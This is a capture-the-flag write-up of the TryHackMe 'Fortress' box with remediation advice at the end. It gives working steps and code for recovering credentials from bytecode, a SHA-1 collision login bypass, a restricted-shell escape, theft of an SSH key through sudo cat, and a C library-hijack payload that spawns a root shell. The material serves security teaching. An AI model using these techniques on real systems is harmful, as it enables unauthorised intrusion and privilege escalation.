# Fortress

**Platform:** TryHackMe
**Category:** Full compromise — bytecode reversing, SHA-1 collision, restricted-shell escape, SUID library hijack

## Summary

A long chain: anonymous FTP leaks a compiled Python backdoor whose credentials are
recoverable by reversing the bytecode; those credentials unlock a custom service that
reveals a secret web directory; a login handler there is "secured" with a broken SHA-1
comparison, bypassed with a real SHA-1 chosen-prefix collision; the response leaks an SSH
key. Three privilege-escalation hops (restricted-shell escape → `sudo cat` key theft →
writable shared library loaded by a SUID binary) lead to root.

## Recon

```
nmap -sC -sV -p- <ip>
22/tcp   open  ssh
5581/tcp open  ftp            # anonymous allowed
5752/tcp open  unknown        # custom service
7331/tcp open  http
```

## Foothold

### Anonymous FTP → compiled Python backdoor

```
ftp <ip> 5581     # anonymous
```

FTP yields `.file` (a Python 2.7 compiled bytecode file) and `marked.txt` (a hint
referencing `/home/veekay/ftp`).

Decompile the bytecode:

```bash
uncompyle6 file.pyc > decompiled.py
```

It is a socket service (`backdoor.py`, the one on port 5752) that hardcodes its
credentials as big integers via `bytes_to_long()`:

```python
usern = 232340432076717036154994
passw = 10555160959732308261529999676324629831532648692669445488
```

Reverse them back to bytes:

```python
from Crypto.Util.number import long_to_bytes
long_to_bytes(usern)   # b'1337-h4x0r'
long_to_bytes(passw)   # b'n3v3r_g0nn4_g1v3_y0u_up'
```

### Custom service → secret directory

```
nc <ip> 5752     # log in with 1337-h4x0r / n3v3r_g0nn4_g1v3_y0u_up
```

The service returns a directory name: `t3mple_0f_y0ur_51n5`.

### Web enumeration

Port 7331 has `troll.html` with a base64 hint in a CSS comment, pointing to two virtual
hosts. Add them to `/etc/hosts`:

```
<ip>  fortress temple.fortress
```

Fuzzing the secret directory name with extensions finds a login page and its live handler:

```
http://<ip>:7331/t3mple_0f_y0ur_51n5.html   # login form, posts to the .php
http://<ip>:7331/t3mple_0f_y0ur_51n5.php    # handler
```

### SHA-1 collision authentication bypass

The handler source (leaked in an HTML comment) gates "login" on a flawed SHA-1 check:

```php
if ($test1 == $test2) reject;
else if (strlen($test2) <= 500 and strlen($test1) <= 600) reject;
else if (strpos(bin2hex($test1),'000000') or strpos(bin2hex($test2),'000000')) reject;
else if (sha1($test1) === sha1($test2)) SUCCESS;
```

So we need **two different inputs** that (a) are long (>500 / >600 bytes), (b) contain no
run of three null bytes, and (c) produce the **same SHA-1 digest**.

Apache's default `LimitRequestLine` (~8 KB) rules out the classic 400 KB+ SHAttered PDF
pair. The minimal, clean (no null-byte runs) identical-prefix messages from the
"SHA-1 is a Shambles" research (sha-mbles.github.io — `messageA`/`messageB`, ~1.5 KB each)
fit. Because they're too large for the URL bar, send them with a script:

```python
import requests
r = requests.get('http://<ip>:7331/t3mple_0f_y0ur_51n5.php',
                 params={'user': open('messageA','rb').read(),
                         'pass': open('messageB','rb').read()})
print(r.text)
```

The response leaks an OpenSSH private key for user `h4rdy`.

## Privilege escalation

### 1. SSH as h4rdy, escape the restricted shell

```bash
ssh -i h4rdy_key h4rdy@<ip>
```

This drops into `rbash` with `$PATH=/home/h4rdy`. Escape via shell built-ins:

```bash
export SHELL=/bin/bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
bash
```

### 2. `sudo cat` → steal j4x0n's key

```
sudo -l
(j4x0n) NOPASSWD: /bin/cat
```

`cat` as another user reads any file they own — including their private key:

```bash
sudo -u j4x0n /bin/cat /home/j4x0n/.ssh/id_rsa
ssh -i j4x0n_key j4x0n@<ip>
```

### 3. Writable shared library loaded by a SUID binary → root

```bash
find / -perm -4000 2>/dev/null
find / -writable 2>/dev/null
# /usr/lib/libfoo.so   -> world-writable
# /opt/bt              -> -rwsrwxr-x root root (SUID), dynamically links libfoo.so
```

A SUID-root binary that loads a world-writable library is a classic hijack: replace the
library with one whose constructor escalates.

```c
// evil.c
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void hijack() {
    setuid(0); setgid(0);
    system("/bin/bash -p");
}
```

```bash
gcc -shared -fPIC -o /usr/lib/libfoo.so evil.c
/opt/bt          # loads libfoo.so as root → constructor runs → root shell
# root@fortress:~#
```

`user.txt` and `root.txt` are in `/home/j4x0n` and `/root`.

## Remediation

- **Don't expose secrets in client-reachable artifacts.** Hardcoded credentials in
  shipped bytecode are trivially recovered — `bytes_to_long` is encoding, not encryption.
  Keep secrets out of distributed code entirely.
- **Lock down FTP.** Disable anonymous access; don't serve sensitive files from it.
- **Use a correct authentication check.** The SHA-1 logic is broken on two counts: SHA-1
  is collision-broken (use a modern hash / proper password verification), and a hash
  comparison is not authentication. Never leak source in HTML comments.
- **Restricted shells are not a security boundary** on their own; combined with a broad
  `sudo` grant (`cat` as another user) they fail completely. Grant `sudo` narrowly and
  avoid commands that can read arbitrary files.
- **Fix the library hijack:** SUID binaries must not load writable libraries; set correct
  ownership/permissions, use `RPATH`/`RUNPATH` carefully, and avoid SUID where possible.
